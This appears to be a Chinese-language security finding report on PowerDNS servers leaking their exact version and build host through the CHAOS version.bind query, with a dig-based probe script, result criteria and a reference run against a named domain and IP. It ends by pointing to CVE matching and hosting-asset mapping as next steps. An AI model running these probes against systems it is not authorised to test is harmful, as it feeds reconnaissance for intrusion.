# PowerDNS 权威服务器 CHAOS TXT version.bind 匿名版本泄露

## 0. 结论与适用面

- 目标：任何以 PowerDNS Authoritative Server 做权威 NS 的域名/IP。
- 缺陷：默认配置下 `version.bind`（CHAOS 类 TXT）把**完整版本串 + 构建主机名**回给任意无凭据查询者。
- 后果：精确版本可直接匹配该版本已知 CVE；构建串可反推打包环境（本例 `dev.cpanel.net` ⇒ cPanel 机房产物）、内部主机命名规则，并与 SOA 的 rname 一起勾勒托管商与共享主机编号。
- 定级：low。版本串本身不构成入侵，只作精确匹配与资产归属的输入。

## 1. 前置条件

1. 能出站到 `<DNS_IP>:53`，UDP 或 TCP 均可（实测两条通道结果一致）。
2. 无需任何凭据、cookie、源 IP 白名单。
3. `dig`（bind-utils / dnsutils）。

## 2. 一键脚本

```bash
#!/usr/bin/env bash
# 用法: bash powerdns_versionbind_probe.sh <DNS_IP> <domain> [port]
set -u
IP=${1:?dns server ip}
DOM=${2:?domain}
PORT=${3:-53}

echo "=== 1) 主判据：版本泄露 ==="
dig @"$IP" -p "$PORT" version.bind TXT CHAOS +time=5 +tries=1
# 命中: version.bind. 0 CH TXT "PowerDNS Authoritative Server x.y.z (built ... by root@<build-host>)"

echo "=== 2) 归属确认：该 IP 是否为目标域权威 ==="
dig @"$IP" -p "$PORT" "$DOM" SOA +tcp +time=5 +tries=1
# 命中: SOA 中 MNAME=ns1.<domain>，RNAME=root.<shared-host>.host

echo "=== 3) 其他 CHAOS 探针（PowerDNS 多半不回，仅作参照） ==="
dig @"$IP" -p "$PORT" hostname.bind TXT CHAOS +time=5 +tries=1
dig @"$IP" -p "$PORT" id.server     TXT CHAOS +time=5 +tries=1

echo "=== 4) 边界：zone 传输（应被拒，不是漏洞） ==="
dig @"$IP" -p "$PORT" "$DOM" AXFR +tcp +time=8 +tries=1 | head -20
# 期望: status: NOTAUTH / ; Transfer failed.

echo "=== 5) 双通道一致性（CN=HOST 校验，排除中间设备伪造） ==="
echo "-- udp"; dig @"$IP" -p "$PORT"        version.bind TXT CHAOS +short +time=5 +tries=1
echo "-- tcp"; dig @"$IP" -p "$PORT" +tcp   version.bind TXT CHAOS +short +time=5 +tries=1
```

## 3. 判据

| 观察 | 判定 |
|---|---|
| `version.bind ... TXT "PowerDNS Authoritative Server x.y.z (... by root@<host>)"` | 版本泄露成立（positive） |
| `ANSWER: 0` / `status: REFUSED` / `NXDOMAIN` | 阴性：已设 `version-string=` 或 `disable-version-string`，或 53 被 ACL 拦 |
| 仅 SOA 通、version.bind 不通 | 仍是权威服务器，只是关了版本串；继续走 SOA/NS 面即可 |
| `AXFR → NOTAUTH / Transfer failed` | 正常（PowerDNS 默认禁 AXFR），zone 无泄露，该维度收工 |
| `hostname.bind` 为空 / REFUSED | 正常，别当阴性证据 |
| UDP 与 TCP 结果不一致 | 中间设备介入，以带 `+tcp` 的结果为准并记录异常 |

## 4. 失败时的常见原因（按概率排序）

1. **把 `dig` 默认的 server 当成目标**：忘了 `@<DNS_IP>`，查的是本机 resolver，返回的是缓存。
2. **没做归属确认**：随便一台开放 53 的机器也能回 version.bind，必须用 SOA（或 `NS` 记录 + 授权链）证明它就是目标域的权威。
3. **UDP 被拦就判死**：运营商/边界设备常丢 UDP/53，必须再用 `+tcp` 复核一次。
4. **把 AXFR 的 NOTAUTH 写成"未授权访问"**：这是默认拒绝，不是缺陷。
5. **把 BIND 的习惯套到 PowerDNS**：`hostname.bind` / `id.server` 在 PowerDNS 上通常为空，仅 `version.bind` 是默认就答的。

## 5. 影响边界

- 泄露内容：软件名 + 精确版本 + 构建时间 + 构建用户名@构建主机名。
- 不泄露：zone 数据（AXFR 被拒）、内部 IP、配置文件内容。
- 后续利用方向：按精确版本核对公开 CVE（PowerDNS 历史上有若干解析器/权威侧缺陷），以及用构建主机名反查托管商与同机房其他资产（本例构建串指向 cPanel 生态，与同 IP 上 2091/tcp 的 cpdavd 面相互印证）。

## 6. 参考实例（il-bet.com / task#192）

```
$ dig @84.200.81.235 version.bind TXT CHAOS +time=5 +tries=1
;; ANSWER SECTION:
version.bind. 0 CH TXT "PowerDNS Authoritative Server 4.9.16 (built Jun 26 2026 00:00:00 by root@bh-centos-9.dev.cpanel.net)"

$ dig @84.200.81.235 il-bet.com SOA +tcp +time=5 +tries=1
il-bet.com. 86400 IN SOA ns1.il-bet.com. root.srv984503988.host. 2026071503 3600 1800 1209600 86400

$ dig @84.200.81.235 il-bet.com AXFR +tcp
;; ->>HEADER<<- opcode: QUERY, status: NOTAUTH, ANSWER: 0
; Transfer failed.
```

- NS = ns1/ns2.il-bet.com（均无 A 记录，NXDOMAIN），说明权威域名本身不被解析、只作 NS 用途。
- `hostname.bind` 返回空；UDP/TCP 双通道 version.bind 结果逐字相同。
- 该 53 端口为源站直连（目标 HTTP 面有 Cloudflare 前置，但 DNS 不在 CF 后面）。